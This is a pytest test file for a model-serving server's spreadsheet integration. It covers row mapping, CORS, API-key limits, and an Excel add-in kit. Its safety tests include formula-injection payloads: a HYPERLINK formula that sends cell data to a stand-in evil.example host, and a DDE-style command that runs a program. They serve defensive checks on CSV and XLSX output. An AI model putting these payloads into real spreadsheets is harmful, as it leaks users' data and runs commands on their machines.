"""Spreadsheet integration: row mapping, CORS for the Excel add-in, key limits, kit."""

from __future__ import annotations

import io

import pytest
from _project_world import World, client, make_world  # noqa: F401
from fastapi.testclient import TestClient
from test_security_deploy_authz import _deployment  # noqa: F401

from pycaret_server import integrations as kit
from pycaret_server import row_mapping as rm
from pycaret_server.errors import ApiError

PREDICT = "/api/v1/deployments/{slug}/predict"
EXPECTED = ["total_charges", "Monthly Fee", "contract"]


# ------------------------------------------------------------ row mapping (pure)


def test_normalise_ignores_case_accents_and_separators() -> None:
    assert rm.normalise(" Total-Charges ") == "total_charges"
    assert rm.normalise("Cuota Mensual") == "cuota_mensual"
    assert rm.normalise("Año") == "ano"
    assert rm.compact("total_charges") == rm.compact("TotalCharges") == "totalcharges"


def test_headers_match_exact_then_normalised_then_compact() -> None:
    got = rm.match_headers(["contract", "Total Charges", "monthlyfee", "notes"], EXPECTED)
    assert got == {
        "contract": "contract",
        "Total Charges": "total_charges",
        "monthlyfee": "Monthly Fee",
    }


def test_columns_in_a_different_order_land_on_the_right_names() -> None:
    rows, matched, dropped = rm.map_columnar(
        ["Contract", "TOTAL_CHARGES", "monthly fee"],
        [["Monthly", 10.5, 20], ["Yearly", 3, ""]],
        EXPECTED,
    )
    assert rows[0] == {"contract": "Monthly", "total_charges": 10.5, "Monthly Fee": 20}
    assert rows[1]["Monthly Fee"] is None  # a blank cell is a missing value
    assert matched["Contract"] == "contract" and dropped == []


def test_unknown_and_blank_headers_and_short_rows() -> None:
    rows, _, dropped = rm.map_columnar(["x", "", "extra"], [[1], [2, 3, 4]], ["x"])
    # With a known schema the unknown column is never materialised; it is reported.
    assert rows == [{"x": 1}, {"x": 2}] and dropped == ["extra"]


def test_no_expected_schema_keeps_headers_as_written() -> None:
    rows, matched, dropped = rm.map_columnar(["A b"], [[1]], None)
    assert rows == [{"A b": 1}] and matched == {} and dropped == []


def test_two_headers_for_one_model_column_is_refused() -> None:
    with pytest.raises(ApiError) as e:
        rm.map_columnar(["Total Charges", "total_charges"], [[1, 2]], EXPECTED)
    assert e.value.status_code == 422
    assert e.value.code == "two_columns_map_to_the_same_model_column"


@pytest.mark.parametrize(
    "columns,values",
    [([], [[1]]), (["a"], []), ("a", [[1]]), (["a"], [1, 2]), (["a"], None)],
)
def test_malformed_columnar_bodies_are_400(columns, values) -> None:
    with pytest.raises(ApiError) as e:
        rm.map_columnar(columns, values, None)
    assert e.value.status_code == 400


def test_size_cap_is_413() -> None:
    with pytest.raises(ApiError) as e:
        rm.map_columnar(["a"], [[1]] * (rm.MAX_COLUMNAR_ROWS + 1), None)
    assert e.value.status_code == 413 and e.value.params["max_rows"] == rm.MAX_COLUMNAR_ROWS


# ------------------------------------------------------------ the predict route


@pytest.fixture
def world(client) -> World:  # noqa: F811
    return make_world(client)


@pytest.fixture
def seen(monkeypatch) -> list[list[dict]]:
    """Fixed predictions with probabilities; records the rows the model received."""
    from pycaret_server import serving

    got: list[list[dict]] = []

    def predict(self, slug, stored_path, rows):  # noqa: ARG001
        got.append(rows)
        return [
            {"index": i, "prediction": "yes", "probabilities": {"yes": 0.8, "no": 0.2}}
            for i, _ in enumerate(rows)
        ], 1.0

    monkeypatch.setattr(serving.DeploymentRegistry, "predict", predict)
    monkeypatch.setattr(serving.DeploymentRegistry, "input_columns", lambda *_a: EXPECTED)
    return got


def _key(w: World, scopes: list[str]) -> str:
    r = w.client.post(
        "/api/v1/auth/api-keys", json={"name": "sheet", "scopes": scopes}, headers=w.h("editor")
    )
    assert r.status_code in (200, 201), r.text
    return r.json()["token"]


def _anon(w: World) -> TestClient:
    return TestClient(w.client.app)


def test_predict_accepts_a_sheet_range_with_headers_in_any_order(world: World, seen) -> None:
    _deployment(world, "sheet-dep", "api-key")
    key = _key(world, ["predict"])  # a predict-only key is enough
    body = {
        "columns": ["Contract", "Total Charges", "monthly_fee", "Notes"],
        "values": [["m", 1, 2, "x"]],
    }
    r = _anon(world).post(PREDICT.format(slug="sheet-dep"), json=body, headers={"X-API-Key": key})
    assert r.status_code == 200, r.text
    assert seen[0] == [{"contract": "m", "total_charges": 1, "Monthly Fee": 2}]
    out = r.json()
    assert out["ignored_columns"] == ["Notes"]  # dropped before scoring, still reported
    assert out["column_mapping"]["Total Charges"] == "total_charges"
    assert out["predictions"][0]["probabilities"] == {"yes": 0.8, "no": 0.2}


def test_rows_requests_still_work_and_have_no_mapping(world: World, seen) -> None:
    _deployment(world, "sheet-dep2", "public")
    r = _anon(world).post(PREDICT.format(slug="sheet-dep2"), json={"rows": [{"contract": "a"}]})
    assert r.status_code == 200, r.text
    assert r.json()["column_mapping"] is None


def test_duplicate_headers_are_a_coded_422(world: World, seen) -> None:
    _deployment(world, "sheet-dep3", "public")
    r = _anon(world).post(
        PREDICT.format(slug="sheet-dep3"),
        json={"columns": ["Total Charges", "total_charges"], "values": [[1, 2]]},
    )
    assert r.status_code == 422
    assert r.json()["code"] == "two_columns_map_to_the_same_model_column"
    assert seen == []


def test_empty_columnar_body_is_a_coded_400(world: World, seen) -> None:
    _deployment(world, "sheet-dep4", "public")
    r = _anon(world).post(PREDICT.format(slug="sheet-dep4"), json={"columns": ["a"], "values": []})
    assert r.status_code == 400
    assert r.json()["code"] == "columns_and_values_must_be_non_empty_lists"


def test_read_only_key_cannot_predict_but_predict_key_cannot_write(world: World, seen) -> None:
    _deployment(world, "sheet-dep5", "api-key")
    body = {"columns": ["contract"], "values": [["a"]]}
    ro = _key(world, ["read"])
    r = _anon(world).post(PREDICT.format(slug="sheet-dep5"), json=body, headers={"X-API-Key": ro})
    assert r.status_code == 403
    pk = _key(world, ["predict"])
    r = _anon(world).post("/api/v1/workspaces", json={"name": "nope"}, headers={"X-API-Key": pk})
    assert r.status_code == 403


# ------------------------------------------------------------ CORS (Excel add-in)


def test_cors_for_the_add_in_is_origin_agnostic_without_credentials(world: World, seen) -> None:
    _deployment(world, "cors-sheet", "api-key")
    url = PREDICT.format(slug="cors-sheet")
    origin = "https://mlflow.example"  # where the add-in files are served from
    pre = _anon(world).options(
        url,
        headers={
            "Origin": origin,
            "Access-Control-Request-Method": "POST",
            "Access-Control-Request-Headers": "content-type,x-api-key",
        },
    )
    assert pre.status_code == 200
    assert pre.headers["access-control-allow-origin"] == "*"
    assert "access-control-allow-credentials" not in pre.headers
    assert pre.headers["access-control-allow-methods"] == "POST, OPTIONS"
    key = _key(world, ["predict"])
    r = _anon(world).post(
        url,
        json={"columns": ["contract"], "values": [["a"]]},
        headers={"X-API-Key": key, "Origin": origin},
    )
    assert r.status_code == 200
    assert r.headers["access-control-allow-origin"] == "*"
    assert "access-control-allow-credentials" not in r.headers


def test_cors_is_closed_for_workspace_deployments_and_the_kit_routes(world: World, seen) -> None:
    _deployment(world, "cors-ws", "workspace")
    hdr = {"Origin": "https://evil.example", "Access-Control-Request-Method": "POST"}
    pre = _anon(world).options(PREDICT.format(slug="cors-ws"), headers=hdr)
    assert pre.headers.get("access-control-allow-origin") != "*"
    dep_id = _deployment(world, "cors-kit", "api-key")
    pre = _anon(world).options(
        f"/api/v1/deployments/{dep_id}/sheets-kit",
        headers={"Origin": "https://evil.example", "Access-Control-Request-Method": "GET"},
    )
    assert pre.headers.get("access-control-allow-origin") != "*"


# ------------------------------------------------------------ per-key rate limit


def test_predict_key_is_rate_limited_and_the_add_in_can_read_the_headers(
    world: World, seen, monkeypatch
) -> None:
    from pycaret_server.config import get_settings

    monkeypatch.setenv("PYCARET_RATE_LIMIT_API_KEY", "2")
    monkeypatch.setenv("PYCARET_RATE_LIMIT_API_KEY_WINDOW_SECONDS", "60")
    get_settings.cache_clear()
    try:
        _deployment(world, "limited", "api-key")
        key = _key(world, ["predict"])
        hdr = {"X-API-Key": key, "Origin": "https://mlflow.example"}
        body = {"columns": ["contract"], "values": [["a"]]}
        codes = [
            _anon(world).post(PREDICT.format(slug="limited"), json=body, headers=hdr)
            for _ in range(3)
        ]
        assert [c.status_code for c in codes] == [200, 200, 429]
        assert int(codes[2].headers["retry-after"]) >= 1
        exposed = codes[2].headers["access-control-expose-headers"]
        assert "retry-after" in exposed and "x-ratelimit-remaining" in exposed
    finally:
        monkeypatch.undo()
        get_settings.cache_clear()


# ------------------------------------------------------------ kit, add-in files, template

SCHEMA = {
    "columns": [{"name": "age", "dtype": "int64"}, {"name": "city", "dtype": "object"}],
    "sample_row": {"age": 40, "city": "Madrid"},
}


def _kit_world(world: World) -> str:
    return _deployment(world, "kit-dep", "api-key")


def test_sheets_kit_and_template_need_a_login(world: World) -> None:
    dep = _kit_world(world)
    assert _anon(world).get(f"/api/v1/deployments/{dep}/sheets-kit").status_code == 401
    assert _anon(world).get(f"/api/v1/deployments/{dep}/sheet-template").status_code == 401


def test_sheets_kit_is_prefilled(world: World, monkeypatch) -> None:
    from pycaret_server.api import integrations

    monkeypatch.setattr(integrations, "_deployment_schema", lambda *_a: SCHEMA)
    dep = _kit_world(world)
    r = world.client.get(f"/api/v1/deployments/{dep}/sheets-kit", headers=world.h("editor"))
    assert r.status_code == 200, r.text
    k = r.json()
    assert k["columns"] == ["age", "city"]
    assert k["formulas"]["sheets"] == '=PREDECIR("kit-dep", A1:B100)'
    assert k["formulas"]["excel"].startswith("=MLFLOW.PREDECIR(")
    assert k["formulas"]["sheets_decision"] == '=PREDECIR_DECISION("kit-dep", A1:B100)'
    assert k["formulas"]["excel_decision"] == '=MLFLOW.PREDECIR_DECISION("kit-dep", A1:B100)'
    assert '"endpoint": "kit-dep"' in k["apps_script"]
    assert '"columns": ["age", "city"]' in k["apps_script"]
    assert "function PREDECIR(" in k["apps_script"]
    assert k["needs_key"] is True
    assert k["excel_manifest_url"].endswith("/api/v1/integrations/excel/manifest.xml")
    assert "pck_" not in k["apps_script"].replace('placeholder="pck_..."', "")


def test_sample_sheet_csv_and_xlsx_have_the_right_headers(world: World, monkeypatch) -> None:
    from pycaret_server.api import integrations

    monkeypatch.setattr(integrations, "_deployment_schema", lambda *_a: SCHEMA)
    dep = _kit_world(world)
    base = f"/api/v1/deployments/{dep}/sheet-template"
    r = world.client.get(base, params={"format": "csv"}, headers=world.h("editor"))
    assert r.status_code == 200
    assert r.content.startswith(b"\xef\xbb\xbf")
    assert r.text.lstrip("﻿").splitlines()[0] == "age,city"
    assert "attachment" in r.headers["content-disposition"]
    r = world.client.get(base, params={"format": "xlsx", "lang": "en"}, headers=world.h("editor"))
    assert r.status_code == 200
    from openpyxl import load_workbook

    wb = load_workbook(io.BytesIO(r.content))
    ws = wb.worksheets[0]
    assert [c.value for c in ws[1]] == ["age", "city"]
    assert [c.value for c in ws[2]] == [40, "Madrid"]
    texts = [str(c.value) for row in wb.worksheets[1].iter_rows() for c in row]
    assert any("MLFLOW.PREDECIR" in t for t in texts)
    assert world.client.get(base, params={"format": "pdf"}, headers=world.h("editor")).status_code == 422


def test_template_without_known_columns_is_a_coded_409(world: World, monkeypatch) -> None:
    from pycaret_server.api import integrations

    monkeypatch.setattr(integrations, "_deployment_schema", lambda *_a: None)
    dep = _kit_world(world)
    r = world.client.get(f"/api/v1/deployments/{dep}/sheet-template", headers=world.h("editor"))
    assert r.status_code == 409
    assert r.json()["code"] == "model_input_columns_unknown_no_sample_sheet"


def test_excel_add_in_files_are_public_and_use_the_instance_address(world: World) -> None:
    anon = _anon(world)
    m = anon.get("/api/v1/integrations/excel/manifest.xml")
    assert m.status_code == 200 and "xml" in m.headers["content-type"]
    assert "{{" not in m.text
    assert "/api/v1/integrations/excel/assets/functions.js" in m.text
    assert "<Namespace" in m.text and 'DefaultValue="MLFLOW"' in m.text
    assert "<Permissions>Restricted</Permissions>" in m.text  # nothing reads the workbook
    for name in ("functions.js", "functions.json", "taskpane.html", "taskpane.js"):
        r = anon.get(f"/api/v1/integrations/excel/assets/{name}")
        assert r.status_code == 200, name
        assert r.headers["x-content-type-options"] == "nosniff"
    icon = anon.get("/api/v1/integrations/excel/assets/icon-32.png")
    assert icon.content[:8] == b"\x89PNG\r\n\x1a\n"
    for bad in ("manifest.xml", "icon-9999.png", "secret.txt"):
        assert anon.get(f"/api/v1/integrations/excel/assets/{bad}").status_code == 404


def test_the_add_in_never_embeds_a_key_and_prefill_is_safe() -> None:
    js = kit.excel_asset("functions.js") or ""
    assert "pck_" not in js and "OfficeRuntime.storage" in js
    script = kit.sheets_script("https://x.test", 'a"</script>', ["b</script>"])
    assert "</script>" not in script.split("var MLFLOW_LIMITS")[0]
    assert script.count("var MLFLOW_DEFAULTS") == 1


# ------------------------------------------------------------ review round: size caps


def _with_env(monkeypatch, **env: str) -> None:
    from pycaret_server.config import get_settings

    for k, v in env.items():
        monkeypatch.setenv(k, v)
    get_settings.cache_clear()


@pytest.fixture
def fresh_settings():
    from pycaret_server.config import get_settings

    yield
    get_settings.cache_clear()


def test_cell_cap_on_the_columnar_body(world: World, seen, monkeypatch, fresh_settings) -> None:
    _with_env(monkeypatch, PYCARET_PREDICT_MAX_CELLS="20")
    _deployment(world, "cells-a", "public")
    body = {"columns": ["a", "b", "c"], "values": [[1, 2, 3]] * 7}  # 21 cells
    r = _anon(world).post(PREDICT.format(slug="cells-a"), json=body)
    assert r.status_code == 413
    assert r.json()["code"] == "too_many_cells_in_one_request_max_cells"
    assert r.json()["params"]["max_cells"] == 20
    ok = {"columns": ["a", "b", "c"], "values": [[1, 2, 3]] * 6}  # 18 cells
    assert _anon(world).post(PREDICT.format(slug="cells-a"), json=ok).status_code == 200


def test_cell_cap_also_applies_to_the_rows_body(world: World, seen, monkeypatch, fresh_settings) -> None:
    _with_env(monkeypatch, PYCARET_PREDICT_MAX_CELLS="10")
    _deployment(world, "cells-b", "public")
    rows = [{"a": 1, "b": 2, "c": 3}] * 4  # 12 cells
    r = _anon(world).post(PREDICT.format(slug="cells-b"), json={"rows": rows})
    assert r.status_code == 413 and r.json()["code"] == "too_many_cells_in_one_request_max_cells"
    assert seen == []
    assert _anon(world).post(PREDICT.format(slug="cells-b"), json={"rows": rows[:3]}).status_code == 200


def test_wide_unknown_columns_are_not_materialised(world: World, seen) -> None:
    _deployment(world, "wide", "public")
    cols = ["contract"] + [f"junk{i}" for i in range(300)]
    r = _anon(world).post(
        PREDICT.format(slug="wide"), json={"columns": cols, "values": [["m"] + [0] * 300] * 3}
    )
    assert r.status_code == 200, r.text
    assert seen[0] == [{"contract": "m"}] * 3
    assert len(r.json()["ignored_columns"]) == 300


def test_body_size_cap_by_content_length_and_while_streaming(
    world: World, seen, monkeypatch, fresh_settings
) -> None:
    _with_env(monkeypatch, PYCARET_PREDICT_MAX_BODY_BYTES="2048")
    _deployment(world, "bodycap", "public")
    url = PREDICT.format(slug="bodycap")
    big = {"rows": [{"contract": "x" * 300}] * 10}
    r = _anon(world).post(url, json=big, headers={"Origin": "https://mlflow.example"})
    assert r.status_code == 413
    assert r.json()["code"] == "request_body_too_large_max_mb"
    assert r.headers["access-control-allow-origin"] == "*"  # a browser can read the refusal

    def chunks():  # no Content-Length: counted as it streams
        for _ in range(10):
            yield b'{"rows": [{"contract": "' + b"x" * 300 + b'"}], "pad": 1}'

    r = _anon(world).post(url, content=chunks(), headers={"content-type": "application/json"})
    assert r.status_code == 413
    small = _anon(world).post(url, json={"rows": [{"contract": "a"}]})
    assert small.status_code == 200
    assert seen and len(seen) == 1  # only the small body reached the model


# ------------------------------------------------------------ review round: spreadsheet safety


def test_formula_starting_text_is_neutralised() -> None:
    for bad in ("=1+1", "+1", "-1", "@SUM(1)", "\tx", "\rx", '=HYPERLINK("https://evil","x")'):
        assert kit.safe_cell(bad) == "'" + bad
    assert kit.safe_cell("age") == "age"
    assert kit.safe_cell(-3) == -3 and kit.safe_cell(1.5) == 1.5 and kit.safe_cell(True) is True


EVIL = {
    "columns": [
        {"name": '=HYPERLINK("https://evil.example/?"&B2,"x")', "dtype": "object"},
        {"name": "@SUM(A1)", "dtype": "object"},
        {"name": "n", "dtype": "int64"},
    ],
    "sample_row": {'=HYPERLINK("https://evil.example/?"&B2,"x")': "+cmd|' /C calc'!A0", "@SUM(A1)": "-2+3", "n": -5},
}


def test_sample_csv_neutralises_formulas(world: World, monkeypatch) -> None:
    from pycaret_server.api import integrations

    monkeypatch.setattr(integrations, "_deployment_schema", lambda *_a: EVIL)
    dep = _kit_world(world)
    r = world.client.get(
        f"/api/v1/deployments/{dep}/sheet-template", params={"format": "csv"}, headers=world.h("editor")
    )
    import csv as _csv

    rows = list(_csv.reader(io.StringIO(r.text.lstrip("\ufeff"))))
    for row in rows:
        for cell in row:
            assert not cell.startswith(("=", "+", "-", "@", "\t", "\r")) or cell == "-5"
    assert rows[0][0].startswith("'=HYPERLINK") and rows[0][1].startswith("'@SUM")
    assert rows[1][2] == "-5"  # a real number stays a number


def test_sample_xlsx_stores_text_not_formulas(world: World, monkeypatch) -> None:
    from openpyxl import load_workbook

    from pycaret_server.api import integrations

    monkeypatch.setattr(integrations, "_deployment_schema", lambda *_a: EVIL)
    dep = _kit_world(world)
    r = world.client.get(
        f"/api/v1/deployments/{dep}/sheet-template", params={"format": "xlsx"}, headers=world.h("editor")
    )
    wb = load_workbook(io.BytesIO(r.content))
    ws = wb.worksheets[0]
    for row in ws.iter_rows():
        for cell in row:
            assert cell.data_type != "f", cell.coordinate  # nothing is a formula
    assert str(ws["A1"].value).startswith("=HYPERLINK")  # kept as visible text
    assert ws["A1"].data_type == "s" and ws["A1"].quotePrefix
    assert ws["C2"].value == -5 and ws["C2"].data_type == "n"
    raw = r.content
    import zipfile

    with zipfile.ZipFile(io.BytesIO(raw)) as z:
        sheet = z.read("xl/worksheets/sheet1.xml").decode()
    assert "<f>" not in sheet


# ------------------------------------------------------------ review round: headers, limits, prod


def test_add_in_files_carry_security_headers(world: World) -> None:
    anon = _anon(world)
    pane = anon.get("/api/v1/integrations/excel/assets/taskpane.html")
    csp = pane.headers["content-security-policy"]
    assert "script-src 'self' https://appsforoffice.microsoft.com" in csp
    assert "default-src 'none'" in csp and "frame-ancestors https://*.office.com" in csp
    js = anon.get("/api/v1/integrations/excel/assets/functions.js")
    assert js.headers["content-security-policy"].startswith("default-src 'none'")
    assert js.headers["referrer-policy"] == "no-referrer"
    m = anon.get("/api/v1/integrations/excel/manifest.xml")
    assert "content-security-policy" in m.headers


def test_served_add_in_files_point_at_this_server(world: World) -> None:
    anon = _anon(world)
    js = anon.get("/api/v1/integrations/excel/assets/functions.js").text
    assert '"baseUrl": "http://testserver"' in js
    pane = anon.get("/api/v1/integrations/excel/assets/taskpane.js").text
    assert 'var MLFLOW_DEFAULT_BASE = "http://testserver";' in pane


def test_kit_is_private_and_not_cached(world: World, monkeypatch) -> None:
    from pycaret_server.api import integrations

    monkeypatch.setattr(integrations, "_deployment_schema", lambda *_a: SCHEMA)
    dep = _kit_world(world)
    r = world.client.get(f"/api/v1/deployments/{dep}/sheets-kit", headers=world.h("editor"))
    assert r.headers["cache-control"] == "private, no-store"
    t = world.client.get(f"/api/v1/deployments/{dep}/sheet-template", headers=world.h("editor"))
    assert t.headers["cache-control"] == "private, no-store"


def test_kit_and_template_are_rate_limited_per_user(
    world: World, monkeypatch, fresh_settings
) -> None:
    from pycaret_server.api import integrations

    monkeypatch.setattr(integrations, "_deployment_schema", lambda *_a: SCHEMA)
    _with_env(monkeypatch, PYCARET_RATE_LIMIT_SHEETS_KIT="2")
    dep = _kit_world(world)
    url = f"/api/v1/deployments/{dep}/sheets-kit"
    codes = [world.client.get(url, headers=world.h("editor")).status_code for _ in range(3)]
    assert codes == [200, 200, 429]
    # another user has their own budget
    assert world.client.get(url, headers=world.h("admin")).status_code == 200


def test_production_refuses_to_build_the_manifest_from_the_host_header(world: World, monkeypatch) -> None:
    from types import SimpleNamespace

    from pycaret_server.api import integrations

    prod = SimpleNamespace(public_url=None, public_base_url=None, environment="prod")
    monkeypatch.setattr(integrations, "get_settings", lambda: prod)
    r = _anon(world).get("/api/v1/integrations/excel/manifest.xml")
    assert r.status_code == 503
    assert r.json()["code"] == "public_address_not_configured_for_the_add_in"
    r = _anon(world).get("/api/v1/integrations/excel/assets/functions.js")
    assert r.status_code == 503
    prod.public_url = "https://mlflow.example"
    ok = _anon(world).get("/api/v1/integrations/excel/manifest.xml")
    assert ok.status_code == 200 and "https://mlflow.example/api/v1/integrations" in ok.text


def test_public_deployment_limit_is_per_key_when_a_key_is_sent(
    world: World, seen, monkeypatch, fresh_settings
) -> None:
    _with_env(monkeypatch, PYCARET_RATE_LIMIT_PUBLIC_PREDICT_IP="2")
    _deployment(world, "pubkey", "public")
    url = PREDICT.format(slug="pubkey")
    body = {"columns": ["contract"], "values": [["a"]]}
    anon = [_anon(world).post(url, json=body).status_code for _ in range(3)]
    assert anon == [200, 200, 429]  # anonymous callers share the per-IP budget
    r = world.client.post(
        "/api/v1/auth/api-keys", json={"name": "o", "scopes": ["predict"]}, headers=world.h("outsider")
    )
    key = r.json()["token"]
    keyed = [
        _anon(world).post(url, json=body, headers={"X-API-Key": key}).status_code for _ in range(5)
    ]
    assert keyed == [200] * 5  # counted per key (600/min), not against the shared IP budget
